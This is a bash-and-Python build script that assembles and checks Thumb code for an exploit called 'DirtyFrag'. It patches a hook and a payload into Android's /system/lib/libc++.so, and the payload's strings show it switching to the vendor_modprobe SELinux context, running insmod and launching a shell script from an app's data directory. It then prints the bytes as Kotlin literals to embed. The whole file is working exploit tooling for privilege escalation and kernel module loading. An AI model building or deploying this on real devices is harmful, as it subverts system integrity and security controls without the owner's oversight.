#!/usr/bin/env bash
# Build the 32-bit DirtyFrag blobs and verify them by *linking at their real
# address* and disassembling.  Offline only: nothing here touches the device.
#
#   payload32.bin   patched into /system/lib/libc++.so at file offset 0x43890
#   hook32.bin      patched at file offset 0x442c0 (4 bytes)
#
# Why this script exists: the upstream chain for these two blobs is aarch64, so
# they had to be rewritten.  Each of the following is a silent-corruption bug if
# typed by hand, so they are asserted mechanically:
#   * a Thumb branch target has bit0 cleared -- the ELF symbol 0x44371 means the
#     code actually starts at 0x44370, one byte lower
#   * the hook's b.w must land exactly on the payload entry, not 1 byte past it
#   * the payload's last b.w must land exactly on sentry+4
#   * every `adr` must point at the string it is supposed to
set -euo pipefail

NDK=${NDK:-/c/Users/stevezmt/AppData/Local/Android/Sdk/ndk/28.2.13676358/toolchains/llvm/prebuilt/windows-x86_64/bin}
CLANG="$NDK/clang.exe"
LD="$NDK/ld.lld.exe"
OBJCOPY="$NDK/llvm-objcopy.exe"
OBJDUMP="$NDK/llvm-objdump.exe"
TRIPLE=armv7a-linux-androideabi30
HERE=$(cd "$(dirname "$0")" && pwd)

HOLE_BYTES=320          # basic_istream<wchar_t>::getline(wchar_t*,int,wchar_t), vaddr 0x43890
PAYLOAD_VA=0x43890
HOOK_VA=0x442c0
BACK_VA=0x442c4         # sentry+4

build() { # $1 stem  $2 link address
    "$CLANG" --target=$TRIPLE -mthumb -c "$HERE/$1.S" -o "$HERE/$1.o"
    "$LD" -Ttext="$2" -o "$HERE/$1.elf" "$HERE/$1.o"
    "$OBJCOPY" -O binary --only-section=.text "$HERE/$1.elf" "$HERE/$1.bin"
    "$OBJDUMP" -d --triple=$TRIPLE "$HERE/$1.elf" > "$HERE/$1.dis"
    printf '%-12s %4d bytes\n' "$1.bin" "$(wc -c <"$HERE/$1.bin")"
}

build hook32    $HOOK_VA
build payload32 $PAYLOAD_VA

SIZE=$(wc -c <"$HERE/payload32.bin")
echo "payload: $SIZE B, hole: $HOLE_BYTES B, left: $((HOLE_BYTES - SIZE)) B"
[ "$SIZE" -le "$HOLE_BYTES" ] || { echo "FAIL: payload does not fit" >&2; exit 1; }
[ "$(wc -c <"$HERE/hook32.bin")" -eq 4 ] || { echo "FAIL: hook is not 4 bytes" >&2; exit 1; }

echo
echo "--- hook32 ---"
sed -n '/<hook_start>/,+2p' "$HERE/hook32.dis"

echo
echo "--- payload32 (head) ---"
sed -n '/<payload_start>/,+30p' "$HERE/payload32.dis"

echo
echo "--- payload32 (tail) ---"
grep -A2 -E '<restore>' "$HERE/payload32.dis" | head -6

python - "$HERE" <<'PY'
import sys, os, re
here = sys.argv[1]
HOOK_VA, PAYLOAD_VA, BACK_VA = 0x442c0, 0x43890, 0x442c4
payload = open(os.path.join(here,'payload32.bin'),'rb').read()

def insns(path):
    out=[]
    for line in open(os.path.join(here,path)):
        m = re.match(r'\s*([0-9a-f]+):\s+([0-9a-f ]+?)\s{2,}(.*)$', line)
        if m: out.append((int(m.group(1),16), m.group(3).strip()))
    return out

# 1. hook must branch to the payload entry
h = insns('hook32.dis')
assert len(h)==1 and h[0][1].startswith('b.w'), h
tgt = int(re.search(r'b\.w\s+(0x[0-9a-f]+)', h[0][1]).group(1),16)
print(f"hook: {h[0][1]}")
assert tgt == PAYLOAD_VA, f"FAIL: hook -> {tgt:#x}, want {PAYLOAD_VA:#x}"

# 2. the payload's last branch must go back to sentry+4
p = insns('payload32.dis')
last = [x for x in p if x[1].startswith('b.w')][-1]
tgt = int(re.search(r'b\.w\s+(0x[0-9a-f]+)', last[1]).group(1),16)
print(f"payload tail: {last[1]}")
assert tgt == BACK_VA, f"FAIL: payload -> {tgt:#x}, want {BACK_VA:#x}"

# 3. every adr must land on a known string
strings = [b"/dev/df\0", b"/proc/self/attr/exec\0", b"u:r:vendor_modprobe:s0\0",
           b"/vendor/bin/insmod\0", b"/vendor/lib/libbinderdebug.so\0",
           b"/data/user_de/0/io.github.ghostlock.dace/files/dfh.sh\0"]
adrs = [x for x in p if x[1].startswith('adr')]
for off, txt in adrs:
    # objdump prints the ADR target without the *4 scaling, so decode the
    # instruction instead of trusting the annotation.
    off0 = off - PAYLOAD_VA
    hw = int.from_bytes(payload[off0:off0+2], 'little')
    assert (hw & 0xF800) == 0xA000, f"adr at {off:#x} is not a 16-bit ADR: {hw:#06x}"
    imm8 = hw & 0xFF
    addr = (((off0 + 4) & ~3) + imm8*4) + PAYLOAD_VA
    rel = addr - PAYLOAD_VA
    assert 0 <= rel < len(payload), f"adr -> {addr:#x} outside blob"
    hit = [s for s in strings if payload[rel:rel+len(s)] == s]
    assert hit, f"adr at {off:#x} -> {addr:#x} (rel {rel:#x}) is not a string: {payload[rel:rel+24]!r}"
    print(f"  adr {off:#04x} -> {addr:#06x} = {hit[0].rstrip(chr(0).encode()).decode()}")

# 4. the write() length operand must equal the context length
ctx = b"u:r:vendor_modprobe:s0"
lens = [x for x in p if re.search(r'movs(\.w)?\tr2', x[1])]
imm = [int(re.search(r'#(0x[0-9a-f]+)', x[1]).group(1),16) for x in lens]
assert len(ctx) in imm, f"no movs r2, #{len(ctx)} among {[hex(i) for i in imm]}"

print("\nOK: hook, return branch, all adr targets and the write() length are consistent")
PY

echo
echo "--- kotlin literals ---"
echo "hook    = $(od -An -tx1 -v "$HERE/hook32.bin" | tr -d ' \n')"
echo "payload = $(od -An -tx1 -v "$HERE/payload32.bin" | tr -d ' \n')"
